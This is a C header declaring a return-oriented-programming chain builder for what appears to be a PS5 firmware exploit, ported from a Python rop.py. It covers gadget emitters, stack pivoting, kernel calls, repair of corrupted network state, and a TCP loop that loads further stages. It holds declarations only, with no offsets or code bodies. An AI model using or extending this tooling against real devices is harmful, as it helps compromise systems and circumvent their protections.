/* ROP chain builder — port of rop.py (class Rop + module helpers).
 *
 * Runtime bases (N, LC, LK) come from the live exploit; static gadget/function
 * offsets come from the bound firmware context (bp_fw_t). Forward references are
 * recorded and patched in bp_rop_build(), exactly as the Python does. */
#pragma once
#include "bp_bytes.h"
#include "bp_fw.h"

/* Kernel / AIO / socket constants (universal across PS5 FW) — from rop.py. */
#define BP_AF_ROUTE 17
#define BP_AF_INET  2
#define BP_AF_UNIX  1
#define BP_SOCK_RAW 3
#define BP_SOCK_STREAM 1
#define BP_SOCK_DGRAM 2
#define BP_AIO_REQ_SIZE 0x28

typedef struct {
    size_t s;  /* slot offset to patch */
    size_t t;  /* chain-relative target (becomes base + t) */
} bp_link;

typedef struct {
    bp_buf buf;
    const bp_fw_t *f;
    uint64_t N, LC, LK_base, base;
    uint64_t conn_fd_loc;
    bp_link *links;
    size_t   nlinks, caplinks;
    int      has_ending;
    int      error;   /* set nonzero if an unbuildable gadget was requested */
} bp_rop;

/* conn_fd_loc < 0 sentinel: pass BP_ROP_DEFAULT_FD to use N + buf_recv + 0x1000. */
#define BP_ROP_DEFAULT_FD UINT64_MAX

void bp_rop_init(bp_rop *r, const bp_fw_t *f, uint64_t N, uint64_t LC,
                 uint64_t LK_base, uint64_t base, uint64_t conn_fd_loc);
void bp_rop_free(bp_rop *r);

/* Position / address helpers. */
size_t   bp_rop_pos(const bp_rop *r);
uint64_t bp_rop_addr(const bp_rop *r, size_t off);
size_t   bp_rop_target(const bp_rop *r);   /* pos()+8 */

/* Primitive emitters. */
void bp_rop_qw(bp_rop *r, uint64_t v);
void bp_rop_nop(bp_rop *r);
void bp_rop_pop_rdi(bp_rop *r, uint64_t v);
void bp_rop_pop_rsi(bp_rop *r, uint64_t v);
void bp_rop_pop_rdx(bp_rop *r, uint64_t v);
void bp_rop_pop_rcx(bp_rop *r, uint64_t v);
void bp_rop_pop_rax(bp_rop *r, uint64_t v);
void bp_rop_store(bp_rop *r);
void bp_rop_pivot(bp_rop *r);
void bp_rop_set_args(bp_rop *r, uint64_t a1, uint64_t a2, uint64_t a3);
void bp_rop_set_args4(bp_rop *r, uint64_t a1, uint64_t a2, uint64_t a3, uint64_t a4);
void bp_rop_set_r8(bp_rop *r, uint64_t value);
void bp_rop_align(bp_rop *r);

/* Calls. lk_off = a field from bp_lk_t; n_off = a field from bp_scenet_t. */
void bp_rop_call_lk(bp_rop *r, uint64_t lk_off);
void bp_rop_call_n(bp_rop *r, uint64_t n_off);

/* Higher-level sequences. */
void bp_rop_notif(bp_rop *r, uint64_t addr);
size_t bp_rop_notif_slot(bp_rop *r);          /* returns slot to patch with msg addr */
void bp_rop_sleep(bp_rop *r, uint64_t us);
void bp_rop_phase0(bp_rop *r);
void bp_rop_repair_timer_mgr(bp_rop *r);
void bp_rop_repair_net_state(bp_rop *r);
void bp_rop_call5_lk(bp_rop *r, uint64_t lk_off, uint64_t a1, uint64_t a2,
                     uint64_t a3, uint64_t a4);
void bp_rop_sysctlbyname_read(bp_rop *r, uint64_t name_addr, uint64_t out_addr,
                              uint64_t lenp_addr);
void bp_rop_sysctlbyname_write(bp_rop *r, uint64_t name_addr, uint64_t val_addr);
void bp_rop_sysctl_read(bp_rop *r, uint64_t mib_addr, uint64_t miblen,
                        uint64_t out_addr, uint64_t lenp_addr);
void bp_rop_ioctl_n(bp_rop *r, uint64_t fd, uint64_t request, uint64_t arg);
void bp_rop_aio_multi_wait_mode0(bp_rop *r, uint64_t ids_addr, uint64_t nids,
                                 uint64_t states_addr, uint64_t timeout_addr);
void bp_rop_halt(bp_rop *r);
void bp_rop_exit_thread(bp_rop *r);
void bp_rop_exit_thread_clean(bp_rop *r);
size_t bp_rop_tcp_send(bp_rop *r, uint64_t length);           /* returns buf_slot */
/* reload_loop: pass recv_slot_out/pivot_slot_out (may be NULL). */
void bp_rop_reload_loop(bp_rop *r, uint64_t dest, uint64_t size,
                        uint64_t conn_fd_loc, uint64_t pre_sleep_us,
                        size_t *recv_slot_out, size_t *pivot_slot_out);
/* reload at a host-selected address; fills source_slots_out[2]. */
void bp_rop_reload_loop_selected(bp_rop *r, uint64_t size, uint64_t conn_fd_loc,
                                 size_t source_slots_out[2]);

/* Gadget/function address helpers (Rop._lc / _lk / _n). */
static inline uint64_t bp_rop_lc(const bp_rop *r, uint64_t o) { return r->LC + o; }
static inline uint64_t bp_rop_lk(const bp_rop *r, uint64_t o) { return r->LK_base + o; }
static inline uint64_t bp_rop_n (const bp_rop *r, uint64_t o) { return r->N + o; }

/* Data placement. */
size_t bp_rop_place(bp_rop *r, const void *data, size_t n);
size_t bp_rop_place_qw(bp_rop *r, uint64_t v);
size_t bp_rop_zeros_blk(bp_rop *r, size_t n);
size_t bp_rop_store_slot(bp_rop *r);

/* Forward-reference patching. */
void bp_rop_set(bp_rop *r, size_t off, uint64_t v);
void bp_rop_link(bp_rop *r, size_t s, size_t t);

/* Finalize. auto_ending mirrors Python's default-True. Returns pointer+len into
 * r->buf (valid until bp_rop_free); does not copy. */
const uint8_t *bp_rop_build(bp_rop *r, int auto_ending, size_t *len_out);

/* Module helpers from rop.py. */
void bp_rtm_get(uint8_t out[0x1EF]);       /* build_rtm_get() */
/* wrap(): prepends a 0x50 header; writes into dst (cap must be >= 0x50+chain_len).
 * Returns total length. */
size_t bp_wrap(uint8_t *dst, size_t cap, const uint8_t *chain, size_t chain_len,
               uint64_t base_addr);
